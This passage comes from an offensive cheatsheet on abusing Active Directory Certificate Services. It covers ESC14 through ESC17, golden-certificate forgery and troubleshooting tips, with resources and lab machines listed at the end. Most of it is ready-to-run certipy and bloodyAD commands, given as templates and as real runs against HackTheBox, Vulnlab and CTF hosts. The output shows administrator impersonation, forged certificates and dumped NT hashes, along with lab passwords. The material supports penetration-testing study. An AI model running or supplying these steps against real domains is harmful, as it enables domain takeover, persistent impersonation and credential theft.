$ certipy req -u 'TANTIVE2205$@roguetwo.keno' -p 'P@ssw0rd' -ca roguetwo-ROGUEDC-CA -target 10.253.163.102 -template Machine -dc-ip 10.253.163.102 -out machine
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[*] Request ID is 18
[*] Successfully requested certificate
[*] Got certificate with DNS Host Name 'Tantive2205.roguetwo.keno'
[*] Certificate object SID is 'S-1-5-21-707884272-3611569477-2906725383-3601'
[*] Saving certificate and private key to 'machine.pfx'
File 'machine.pfx' already exists. Overwrite? (y/n - saying no will save with a unique filename): y
[*] Wrote certificate and private key to 'machine.pfx'
```

```
$ openssl pkcs12 -in machine.pfx -nokeys -passin pass: -out mcert.pem
$ openssl x509 -in mcert.pem -noout -text | awk '/Subject Key Identifier/{getline; gsub(/[ :]/,""); print}'
0C1BB01F0A80DDACFB2C8F9EDD1D324B5ECFF3EA
```

```
$ KRB5CCNAME=tantive2205.ccache bloodyAD -H ROGUEDC.roguetwo.keno -d roguetwo.keno -u 'TANTIVE2205$' -k set object 'CN=Nalo.Quarr,OU=Officiers,OU=Crew,DC=roguetwo,DC=keno' altSecurityIdentities -v "X509:<SKI>0C1BB01F0A80DDACFB2C8F9EDD1D324B5ECFF3EA"
[+] CN=Nalo.Quarr,OU=Officiers,OU=Crew,DC=roguetwo,DC=keno's altSecurityIdentities has been updated
```

Or read the SKI and set it in one command

```
KRB5CCNAME=tantive2205.ccache bloodyAD -H ROGUEDC.roguetwo.keno -d roguetwo.keno -u 'TANTIVE2205$' -k set object 'CN=Nalo.Quarr,OU=Officiers,OU=Crew,DC=roguetwo,DC=keno' altSecurityIdentities -v "X509:<SKI>$(openssl x509 -in mcert.pem -noout -text | awk '/Subject Key Identifier/{getline; gsub(/[ :]/,""); print}')"
```

```
$ KRB5CCNAME=tantive2205.ccache bloodyAD -H ROGUEDC.roguetwo.keno -d roguetwo.keno -u 'TANTIVE2205$' -k get object 'CN=Nalo.Quarr,OU=Officiers,OU=Crew,DC=roguetwo,DC=keno' --attr altSecurityIdentities

distinguishedName: CN=Nalo.Quarr,OU=Officiers,OU=Crew,DC=roguetwo,DC=keno
altSecurityIdentities: X509:<SKI>0C1BB01F0A80DDACFB2C8F9EDD1D324B5ECFF3EA
```

```
$ certipy auth -pfx machine.pfx -username 'Nalo.Quarr' -domain roguetwo.keno -dc-ip 10.253.163.102
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN DNS Host Name: 'Tantive2205.roguetwo.keno'
[*]     Security Extension SID: 'S-1-5-21-707884272-3611569477-2906725383-3601'
[!] The provided username does not match the identity found in the certificate: 'Nalo.Quarr' - 'Tantive2205$'
Do you want to continue? (Y/n): Y
[*] Using principal: 'nalo.quarr@roguetwo.keno'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'nalo.quarr.ccache'
[*] Wrote credential cache to 'nalo.quarr.ccache'
[*] Trying to retrieve NT hash for 'nalo.quarr'
[*] Got hash for 'nalo.quarr@roguetwo.keno': aad3b435b51404eeaad3b435b51404ee:87feb5447671e64bd7d231e945450414
```

Scenario B: the target has an `X509:<RFC822>` mapping on an email address. With write access to another user who can enroll in a template that puts the email in the certificate, set that user's `mail` to the mapped address, request a certificate and authenticate as the target.

Set the mapping on the target (needs write access to it)

```
$ bloodyAD --host dc01.scepter.htb -d scepter.htb -s -k -u h.brown set object p.adams altSecurityIdentities -v 'X509:<RFC822>p.adams@scepter.htb'
[+] p.adams's altSecurityIdentities has been updated
```

Point the mail of the victim to the same address

```
$ bloodyAD --host dc01.scepter.htb -d scepter.htb -u a.carter -p P@ssw0rd set object d.baker mail -v p.adams@scepter.htb
[+] d.baker's mail has been updated
```

```
$ certipy req -u d.baker -hashes :18b5fb0d99e7a475316213c15b6f22ce -ca scepter-DC01-CA -template StaffAccessCertificate -dc-ip 10.129.6.117
Certipy v4.8.2 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[*] Successfully requested certificate
[*] Request ID is 5
[*] Got certificate without identification
[*] Certificate has no object SID
[*] Saved certificate and private key to 'd.baker.pfx'
```

```
$ certipy auth -pfx d.baker.pfx -dc-ip 10.129.6.117 -user p.adams -domain scepter.htb
Certipy v4.8.2 - by Oliver Lyak (ly4k)

[!] Could not find identification in the provided certificate
[*] Using principal: p.adams@scepter.htb
[*] Trying to get TGT...
[*] Got TGT
[*] Saved credential cache to 'p.adams.ccache'
[*] Trying to retrieve NT hash for 'p.adams'
[*] Got hash for 'p.adams@scepter.htb': aad3b435b51404eeaad3b435b51404ee:1b925c524f447bb821a8789c4b118ce0
```

### ESC15

Also called EKUwu (CVE-2024-49019). A schema version 1 template with an enrollee supplied subject lets you inject application policies into the request. Scenario A adds Client Authentication, scenario B adds Certificate Request Agent.

Scenario A

```
$ certipy req -u $username@$domain -p $password -dc-ip $dc_ip -target $dc_host -ca $ca -template $template -upn administrator@$domain -sid $administrator_sid -application-policies 'Client Authentication'
$ certipy auth -pfx administrator.pfx -dc-ip $dc_ip -ldap-shell
```

```
$ certipy req -u 'dator$@hack.lu' -p 'vy6A8VGpN7gMxZ' -dc-ip 10.244.0.10 -target dc01.hack.lu -ca hack-DC01-CA -template 'köttbullar' -upn administrator@hack.lu -sid S-1-5-21-215134972-1129381140-2588549801-500 -application-policies 'Client Authentication'
Certipy v5.0.3 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[*] Request ID is 6
[*] Successfully requested certificate
[*] Got certificate with UPN 'administrator@hack.lu'
[*] Certificate object SID is 'S-1-5-21-215134972-1129381140-2588549801-500'
[*] Saving certificate and private key to 'administrator.pfx'
[*] Wrote certificate and private key to 'administrator.pfx'
```

Writeup: [AKTIVKATALOG](https://seriotonctf.github.io/AKTIVKATALOG-1-Hack-lu-CTF-2025/#ESC15)

Scenario B

```
$ certipy req -u $username@$domain -p $password -dc-ip $dc_ip -target $dc_host -ca $ca -template WebServer -application-policies 'Certificate Request Agent'
$ certipy req -u $username@$domain -p $password -dc-ip $dc_ip -target $dc_host -ca $ca -template User -pfx $username.pfx -on-behalf-of '$domain\administrator'
$ certipy auth -pfx administrator.pfx -dc-ip $dc_ip
```

```
$ certipy req -dc-ip 10.129.218.24 -ca tombwatcher-CA-1 -u cert_admin@tombwatcher.htb -p P@ssw0rd -template WebServer -application-policies 'Certificate Request Agent'
Certipy v5.0.2 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[*] Request ID is 4
[*] Successfully requested certificate
[*] Got certificate without identity
[*] Certificate has no object SID
[*] Try using -sid to set the object SID or see the wiki for more details
[*] Saving certificate and private key to 'cert_admin.pfx'
[*] Wrote certificate and private key to 'cert_admin.pfx'
```

```
$ certipy req -dc-ip 10.129.218.24 -ca tombwatcher-CA-1 -u cert_admin@tombwatcher.htb -p P@ssw0rd -template User -pfx cert_admin.pfx -on-behalf-of 'TOMBWATCHER\Administrator'
Certipy v5.0.2 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[*] Request ID is 5
[*] Successfully requested certificate
[*] Got certificate with UPN 'Administrator@tombwatcher.htb'
[*] Certificate object SID is 'S-1-5-21-1392491010-1358638721-2126982587-500'
[*] Saving certificate and private key to 'administrator.pfx'
[*] Wrote certificate and private key to 'administrator.pfx'
```

```
$ certipy auth -pfx administrator.pfx -dc-ip 10.129.218.24
Certipy v5.0.2 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'Administrator@tombwatcher.htb'
[*]     Security Extension SID: 'S-1-5-21-1392491010-1358638721-2126982587-500'
[*] Using principal: 'administrator@tombwatcher.htb'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'administrator.ccache'
[*] Wrote credential cache to 'administrator.ccache'
[*] Trying to retrieve NT hash for 'administrator'
[*] Got hash for 'administrator@tombwatcher.htb': aad3b435b51404eeaad3b435b51404ee:f61db423bebe3328d33af26741afe5fc
```

### ESC16

The CA has the SID security extension disabled for every template (`find` shows `Disabled Extensions : 1.3.6.1.4.1.311.25.2`). It works like [ESC9](#esc9) on any template, including User.

```
$ certipy account -u $username@$domain -p $password -dc-ip $dc_ip -user $victim -upn administrator update
$ certipy req -u $victim@$domain -hashes :$victim_hash -dc-ip $dc_ip -target $dc_host -ca $ca -template User -upn administrator@$domain -sid $administrator_sid
$ certipy account -u $username@$domain -p $password -dc-ip $dc_ip -user $victim -upn $victim update
$ certipy auth -pfx administrator.pfx -dc-ip $dc_ip -domain $domain
```

```
$ certipy account -u 'p.agila@fluffy.htb' -p prometheusx-303 -dc-ip 10.129.73.41 -upn 'administrator' -user 'ca_svc' update
Certipy v5.0.2 - by Oliver Lyak (ly4k)

[*] Updating user 'ca_svc':
    userPrincipalName                   : administrator
[*] Successfully updated 'ca_svc'
```

```
$ certipy req -u ca_svc@fluffy.htb -hashes :ca0f4f9e9eb8a092addf53bb03fc98c8 -dc-ip 10.129.73.41 -target dc01.fluffy.htb -ca fluffy-DC01-CA -template User -upn administrator@fluffy.htb -sid S-1-5-21-497550768-2797716248-2627064577-500
Certipy v5.0.2 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[*] Request ID is 16
[*] Successfully requested certificate
[*] Got certificate with UPN 'administrator'
[*] Certificate has no object SID
[*] Saving certificate and private key to 'administrator.pfx'
[*] Wrote certificate and private key to 'administrator.pfx'
```

```
$ certipy account -u 'p.agila@fluffy.htb' -p prometheusx-303 -dc-ip 10.129.73.41 -upn 'ca_svc' -user 'ca_svc' update
Certipy v5.0.2 - by Oliver Lyak (ly4k)

[*] Updating user 'ca_svc':
    userPrincipalName                   : ca_svc
[*] Successfully updated 'ca_svc'
```

```
$ certipy auth -pfx administrator.pfx -dc-ip 10.129.73.41 -domain fluffy.htb
Certipy v5.0.2 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'administrator'
[*] Using principal: 'administrator@fluffy.htb'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'administrator.ccache'
[*] Wrote credential cache to 'administrator.ccache'
[*] Trying to retrieve NT hash for 'administrator'
[*] Got hash for 'administrator@fluffy.htb': aad3b435b51404eeaad3b435b51404ee:8da83a3fa618b6e3a00e93f676c92a6e
```

### ESC17

The template lets the enrollee supply the subject and allows server authentication. Request a certificate for any server name, for example a WSUS or web server, and use it to impersonate that server.

```
certipy req -u $username@$domain -p $password -dc-ip $dc_ip -target $dc_host -ca $ca -template $template -dns $server_fqdn
```

```
$ KRB5CCNAME=jaylee.clifton.ccache certipy req -k -target DC01.logging.htb -ca logging-DC01-CA -template UpdateSrv -dns wsus.logging.htb
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[!] DC host (-dc-host) not specified and Kerberos authentication is used. This might fail
[!] DNS resolution failed: The DNS query name does not exist: DC01.logging.htb.
[!] Use -debug to print a stacktrace
[!] DNS resolution failed: The DNS query name does not exist: LOGGING.HTB.
[!] Use -debug to print a stacktrace
[*] Requesting certificate via RPC
[*] Request ID is 14
[*] Successfully requested certificate
[*] Got certificate with DNS Host Name 'wsus.logging.htb'
[*] Certificate has no object SID
[*] Try using -sid to set the object SID or see the wiki for more details
[*] Saving certificate and private key to 'wsus.pfx'
[*] Wrote certificate and private key to 'wsus.pfx'
```

Reference: [Using ADCS to attack HTTPS enabled WSUS clients](https://blog.digitrace.de/2026/01/using-adcs-to-attack-https-enabled-wsus-clients/)

## Persistence

### Golden Certificate

With admin rights on the CA server, back up the CA certificate and private key, then forge a certificate for any user. Forged certificates keep working after password changes, until the CA certificate is revoked.

```
$ certipy ca -u $username@$domain -p $password -dc-ip $dc_ip -target $ca_host -ca $ca -backup
$ certipy forge -ca-pfx $ca.pfx -upn administrator@$domain -sid $administrator_sid
$ certipy auth -pfx administrator_forged.pfx -dc-ip $dc_ip
```

```
$ certipy ca -backup -ca 'CA' -username sccadmin -p '7ujm&UJM' -target-ip MS01.push.vl
Certipy v4.8.2 - by Oliver Lyak (ly4k)

[*] Creating new service
[*] Creating backup
[*] Retrieving backup
[*] Got certificate and private key
[*] Saved certificate and private key to 'CA.pfx'
[*] Cleaning up
```

```
$ certipy forge -ca-pfx CA.pfx -upn administrator@push.vl -subject 'CN=Administrator,CN=Users,DC=PUSH,DC=VL'
Certipy v4.8.2 - by Oliver Lyak (ly4k)

[*] Saved forged certificate and private key to 'administrator_forged.pfx'
```

With a CA PFX found elsewhere, protected by a password

```
$ certipy forge -ca-pfx cert.pfx -ca-password password -upn administrator@certificate.htb -out administrator.pfx
Certipy v5.0.2 - by Oliver Lyak (ly4k)

[*] Saving forged certificate and private key to 'administrator.pfx'
[*] Wrote forged certificate and private key to 'administrator.pfx'
```

```
$ certipy auth -pfx administrator.pfx -domain certificate.htb -dc-ip 10.129.99.192
Certipy v5.0.2 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'administrator@certificate.htb'
[*] Using principal: 'administrator@certificate.htb'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'administrator.ccache'
[*] Wrote credential cache to 'administrator.ccache'
[*] Trying to retrieve NT hash for 'administrator'
[*] Got hash for 'administrator@certificate.htb': aad3b435b51404eeaad3b435b51404ee:d804304519bf0143c14cbf1c024408c6
```

## Gotchas

### Strong Certificate Mapping

Since February 2025, domain controllers move to Full Enforcement mode when the `StrongCertificateBindingEnforcement` registry key is not set (KB5014754). They refuse certificates that are not strongly mapped, so a certificate without the SID of the account fails with `Object SID mismatch`. Add `-sid` with the SID of the user you impersonate, and check the `Certificate object SID` line in the `req` output.

`-sid` only helps when the CA itself knows the SID extension. If the CA was never patched for KB5014754 (older than May 2022), it drops the SID even when you supply it, so the certificate still has no SID and `auth` fails on a patched DC. [Certipy issue #208](https://github.com/ly4k/Certipy/issues/208) covers this: against an unpatched CA, fall back to ESC15 or ESC9/ESC10 instead of relying on the SID extension.

### Key Size

Some templates require a 4096 bit key. `find` shows `Minimum RSA Key Length : 4096`, and the request fails with `CERTSRV_E_KEY_LENGTH`.

```
certipy req -u $username@$domain -p $password -dc-ip $dc_ip -target $dc_host -ca $ca -template $template -key-size 4096
```

### Kerberos

Sync your clock with the DC, use hostnames and set `-dc-host` and `-target`. Certipy warns when they are missing.

```
$ sudo ntpdate $dc_ip
$ KRB5CCNAME=$username.ccache certipy req -k -no-pass -target $dc_host -dc-host $dc_host -ca $ca -template $template
```

### DNS

`DNS resolution failed` means Certipy could not resolve the DC or the domain. Add them to your hosts file, or point Certipy at the DC with `-ns $dc_ip`, and add `-dns-tcp` through a SOCKS proxy.

## Resources

- https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation
- https://harmj0y.medium.com/certified-pre-owned-a22285fc0a3f
- https://mayfly277.github.io/posts/GOADv2-pwning-part6/
- https://mayfly277.github.io/posts/ADCS-part14/
- https://ppn.snovvcrash.rocks/pentest/infrastructure/ad/ad-cs-abuse
- https://book.hacktricks.xyz/windows-hardening/active-directory-methodology/ad-certificates/domain-escalation
- https://swisskyrepo.github.io/InternalAllTheThings/active-directory/ad-adcs-certificate-services/#adcs-enumeration
- https://vulndev.io/2023/07/01/vl-intercept-walkthrough/
- https://www.bulletproof.co.uk/blog/abusing-esc13-from-linux
- https://logan-goins.com/2024-05-04-ADCS/
- https://www.tarlogic.com/blog/ad-cs-esc7-attack/
- Abusing Active Directory Certificate Services by Black Hills: [part 1](https://www.blackhillsinfosec.com/abusing-active-directory-certificate-services-part-one/), [part 2](https://www.blackhillsinfosec.com/abusing-active-directory-certificate-services-part-2/), [part 3](https://www.blackhillsinfosec.com/abusing-active-directory-certificate-services-part-3/), [part 4](https://www.blackhillsinfosec.com/abusing-active-directory-certificate-services-part-4/)
- https://posts.specterops.io/adcs-esc14-abuse-technique-333a004dc2b9
- https://posts.specterops.io/adcs-esc14-abuse-technique-333a004dc2b9#4a82
- https://blog.digitrace.de/2026/01/using-adcs-to-attack-https-enabled-wsus-clients/
- https://sensepost.com/blog/2025/diving-into-ad-cs-exploring-some-common-error-messages/
- [certipyPermParse.py by Yeeb1](https://github.com/Yeeb1/shelf/tree/main/tools#certipypermparsepy---parse-certipy-json-output-for-acl-anomalies)
- https://0xdf.gitlab.io/

## Practice

Machines used for the examples in this cheatsheet:

- **HackTheBox:** Authority, Certificate, Certified, Fluffy, Fries, Ghostlink, Logging, Manager, Mirage, Mist, PingPong, Scepter, Sizzle, TombWatcher
- **Vulnlab:** Intercept, Push, [Sendai](https://seriotonctf.github.io/Sendai-Vulnlab/), [Shibuya](https://seriotonctf.github.io/Shibuya-Vulnlab/), Shinra, VulnCicada
- **Kenolab:** RogueTwo
- **CTF:** [AKTIVKATALOG](https://seriotonctf.github.io/AKTIVKATALOG-1-Hack-lu-CTF-2025/) (Hack.lu CTF 2025)
